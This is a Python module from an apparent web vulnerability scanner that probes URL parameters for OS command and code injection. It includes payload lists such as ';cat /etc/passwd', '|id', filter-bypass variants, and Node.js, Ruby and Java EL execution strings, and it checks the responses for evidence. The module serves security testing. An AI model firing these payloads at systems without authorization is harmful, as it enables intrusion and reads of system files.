"""Remote Code Execution detection - Command Injection, Code Injection."""

import re
from typing import List
from modules.base import BaseModule
from core.config import Finding

CMD_PAYLOADS_LINUX = [
    (";expr {r1} - {r2}", "linux_semicolon_expr"),
    ("|expr {r1} - {r2}", "linux_pipe_expr"),
    ("`expr {r1} - {r2}`", "linux_backtick_expr"),
    ("$(expr {r1} - {r2})", "linux_subshell_expr"),
    ("%0aexpr {r1} - {r2}", "linux_newline_expr"),
    ("||expr {r1} - {r2}", "linux_or_expr"),
    (";echo $(({r1}-{r2}))", "linux_semicolon_arith"),
    ("|echo $(({r1}-{r2}))", "linux_pipe_arith"),
    ("$(echo $(({r1}-{r2})))", "linux_nested_subshell"),
    ("{orig}%0a%0did -u", "linux_crlf_id"),
    (";cat /etc/passwd", "linux_cat_passwd"),
    ("|cat /etc/passwd", "linux_pipe_passwd"),
    ("$(cat /etc/passwd)", "linux_subshell_passwd"),
    ("`cat /etc/passwd`", "linux_backtick_passwd"),
    (";id", "linux_id"),
    ("|id", "linux_pipe_id"),
    # Bypass payloads
    (";expr%09{r1}%09-%09{r2}", "linux_tab_bypass"),
    (";{cat,/etc/passwd}", "linux_brace_bypass"),
    (";c'a't /etc/passwd", "linux_quote_bypass"),
    (";c\"a\"t /etc/passwd", "linux_dquote_bypass"),
    (";/???/??t /etc/passwd", "linux_wildcard_bypass"),
    (";$(printf '\\x63\\x61\\x74') /etc/passwd", "linux_printf_bypass"),
]

CMD_PAYLOADS_WINDOWS = [
    ("&set /A {r1}-{r2}", "win_ampersand_set"),
    ("|set /A {r1}-{r2}", "win_pipe_set"),
    ("&&set /A {r1}-{r2}", "win_and_set"),
    (";type c:\\windows\\win.ini", "win_type_winini"),
    ("|type c:\\windows\\win.ini", "win_pipe_winini"),
    ("& type c:\\windows\\win.ini", "win_amp_winini"),
    ("| dir c:\\", "win_pipe_dir"),
    ("& echo {r1}", "win_amp_echo"),
    ("| echo {r1}", "win_pipe_echo"),
]

CODE_PAYLOADS = [
    # PHP
    (";echo {r1}*{r2};", str, "php_echo_mul", "PHP"),
    ("${{{r1}*{r2}}}", str, "php_expr", "PHP"),
    ("'.print({r1}*{r2}).'", str, "php_print", "PHP"),
    # Python
    ("'+str({r1}*{r2})+'", str, "python_str", "Python"),
    (".__class__.__mro__", None, "python_mro", "Python"),
    # Ruby
    ("#{{system('expr {r1} - {r2}')}}", str, "ruby_system", "Ruby"),
    ("#{{{r1}*{r2}}}", str, "ruby_interpolation", "Ruby"),
    # Node.js
    ("'+require('child_process').execSync('expr {r1} - {r2}')+'", str, "nodejs_exec", "Node.js"),
    ("'+global.process.mainModule.require('child_process').execSync('id')+'", None, "nodejs_global", "Node.js"),
    # Perl
    (";print {r1}*{r2};", str, "perl_print", "Perl"),
    # Java EL
    ("${{T(java.lang.Runtime).getRuntime().exec('id')}}", None, "java_el_runtime", "Java"),
    ("${{{r1}*{r2}}}", str, "java_el_math", "Java"),
]


class RCEModule(BaseModule):
    name = "rce"
    description = "Remote Code Execution (Command Injection, Code Injection)"

    async def scan(self, url: str) -> List[Finding]:
        findings = []
        params = self._extract_params(url)
        if not params:
            return findings

        for param_name in params:
            cmd_finding = await self._test_command_injection(url, param_name)
            if cmd_finding:
                findings.append(cmd_finding)
                continue

            code_finding = await self._test_code_injection(url, param_name)
            if code_finding:
                findings.append(code_finding)

        return findings

    async def _test_command_injection(self, url: str, param: str) -> Finding | None:
        original_val = self._extract_params(url).get(param, "")
        r1 = self._random_int(100000, 200000)
        r2 = self._random_int(10000, 99999)
        expected_math = str(r1 - r2)

        # Linux command injection
        for payload_template, payload_name in CMD_PAYLOADS_LINUX[:12]:
            payload = payload_template.format(
                orig=original_val, r1=r1, r2=r2
            )
            full = f"{original_val}{payload}" if not payload.startswith(original_val) else payload

            self._log_payload(payload_name, url)
            test_url = self._replace_param(url, param, full)
            resp = await self.http.get(test_url)

            if resp.error:
                self._log_payload_err(payload_name, resp.error)
                continue

            # Check math result
            if expected_math in resp.text:
                self._log_hit(payload_name, url)
                return self._make_finding(
                    severity="critical",
                    title=f"OS Command Injection ({payload_name})",
                    url=url,
                    description=f"Command injection in parameter '{param}'. "
                                f"expr {r1}-{r2}={expected_math} computed on server.",
                    evidence=f"Expected '{expected_math}' found in response",
                    param=param, payload=full,
                    remediation="Never pass user input to system commands. Use language APIs.",
                    cwe="CWE-78", owasp="A05:2025 Injection", cvss=9.8,
                )

            # Check /etc/passwd
            if re.search(r"root:.*?:0:0:", resp.text):
                self._log_hit(payload_name, url)
                return self._make_finding(
                    severity="critical",
                    title=f"OS Command Injection - /etc/passwd ({payload_name})",
                    url=url,
                    description=f"Command injection confirmed via /etc/passwd read in '{param}'.",
                    evidence=resp.text[:200], param=param, payload=full,
                    remediation="Eliminate system command calls.",
                    cwe="CWE-78", owasp="A05:2025 Injection", cvss=9.8,
                )

            # Check uid=
            if re.search(r"(u|g)id=\d+", resp.text):
                self._log_hit(payload_name, url)
                return self._make_finding(
                    severity="critical",
                    title=f"OS Command Injection - id ({payload_name})",
                    url=url,
                    description=f"Command injection: 'id' output found in response for '{param}'.",
                    evidence=resp.text[:200], param=param, payload=full,
                    remediation="Never pass user input to shell commands.",
                    cwe="CWE-78", owasp="A05:2025 Injection", cvss=9.8,
                )

        # Windows command injection
        for payload_template, payload_name in CMD_PAYLOADS_WINDOWS[:5]:
            payload = payload_template.format(orig=original_val, r1=r1, r2=r2)
            full = f"{original_val}{payload}" if not payload.startswith(original_val) else payload

            self._log_payload(payload_name, url)
            test_url = self._replace_param(url, param, full)
            resp = await self.http.get(test_url)

            if resp.error:
                continue

            if expected_math in resp.text or "for 16-bit app support" in resp.text:
                self._log_hit(payload_name, url)
                return self._make_finding(
                    severity="critical",
                    title=f"OS Command Injection - Windows ({payload_name})",
                    url=url,
                    description=f"Windows command injection in parameter '{param}'.",
                    evidence=resp.text[:200], param=param, payload=full,
                    remediation="Use safe APIs instead of shell execution.",
                    cwe="CWE-78", owasp="A05:2025 Injection", cvss=9.8,
                )

        return None

    async def _test_code_injection(self, url: str, param: str) -> Finding | None:
        original_val = self._extract_params(url).get(param, "")
        r1 = self._random_int(100000, 200000)
        r2 = self._random_int(10000, 99999)
        expected_mul = str(r1 * r2)
        expected_sub = str(r1 - r2)

        for payload_template, expect_fn, payload_name, lang in CODE_PAYLOADS:
            payload = payload_template.format(r1=r1, r2=r2)

            if expect_fn is not None:
                expected = expected_mul if "*" in payload_template else expected_sub
            else:
                expected = None

            self._log_payload(f"code-{payload_name}", url)
            test_url = self._replace_param(url, param, f"{original_val}{payload}")
            resp = await self.http.get(test_url)

            if resp.error:
                continue

            if expected and expected in resp.text:
                self._log_hit(f"code-{payload_name}", url)
                return self._make_finding(
                    severity="critical",
                    title=f"Code Injection ({lang} - {payload_name})",
                    url=url,
                    description=f"Server-side code injection in '{param}'. "
                                f"{lang} code evaluated with user input.",
                    evidence=f"Computed value '{expected}' found in response",
                    param=param, payload=payload,
                    remediation=f"Never use eval() or similar with user input in {lang}.",
                    cwe="CWE-94", owasp="A05:2025 Injection", cvss=9.8,
                )

        return None
